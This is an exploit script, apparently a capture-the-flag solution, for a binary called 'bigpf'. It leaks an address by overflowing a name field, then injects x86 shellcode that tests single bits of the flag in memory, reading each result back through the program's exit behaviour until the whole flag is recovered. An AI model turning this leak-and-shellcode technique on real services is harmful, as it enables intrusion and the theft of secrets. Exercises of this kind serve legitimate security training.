```python
#! /usr/bin/env python

from dpf import *
target.arch = Architecture.x86


def leak_byte(offset):
    v = 0
    for bit in range(8):
        while True:
            f = Flow.execute('./bigpf')
            # f = Flow.connect_tcp('bigprisonfence.termsec.net', 49782)

            f.until('NAME PROGRAM\n')
            f.writeline('A' * 32)
            line = f.readline().strip()
            if len(line) != 45:
                # address contains a nul byte, retry
                f.kill()
                continue
            flag_addr = U(line[-4:])

            f.until('LOAD PROGRAM\n')
            shellcode = asm('''
                mov   eax,        0x%08x
                mov   ebx,        0x00000000
                test  byte [eax], 0x%02x
                sete  bl
                mov   eax,        0x00000001
                int   0x80
            ''' % (flag_addr + offset, 1 << bit))
            f.write(P32(len(shellcode)) + shellcode, echo=False)

            try:
                line = f.readline()
                if line == 'THANK YOU\n':
                    v |= 1 << bit
            except EOFError:
                pass
            break
    return chr(v)


flag = ''
o = len(flag)
while True:
    c = leak_byte(o)
    if c == '\0':
        break
    flag, o = flag + c, o + 1

print 'Here is the flag:', flag
```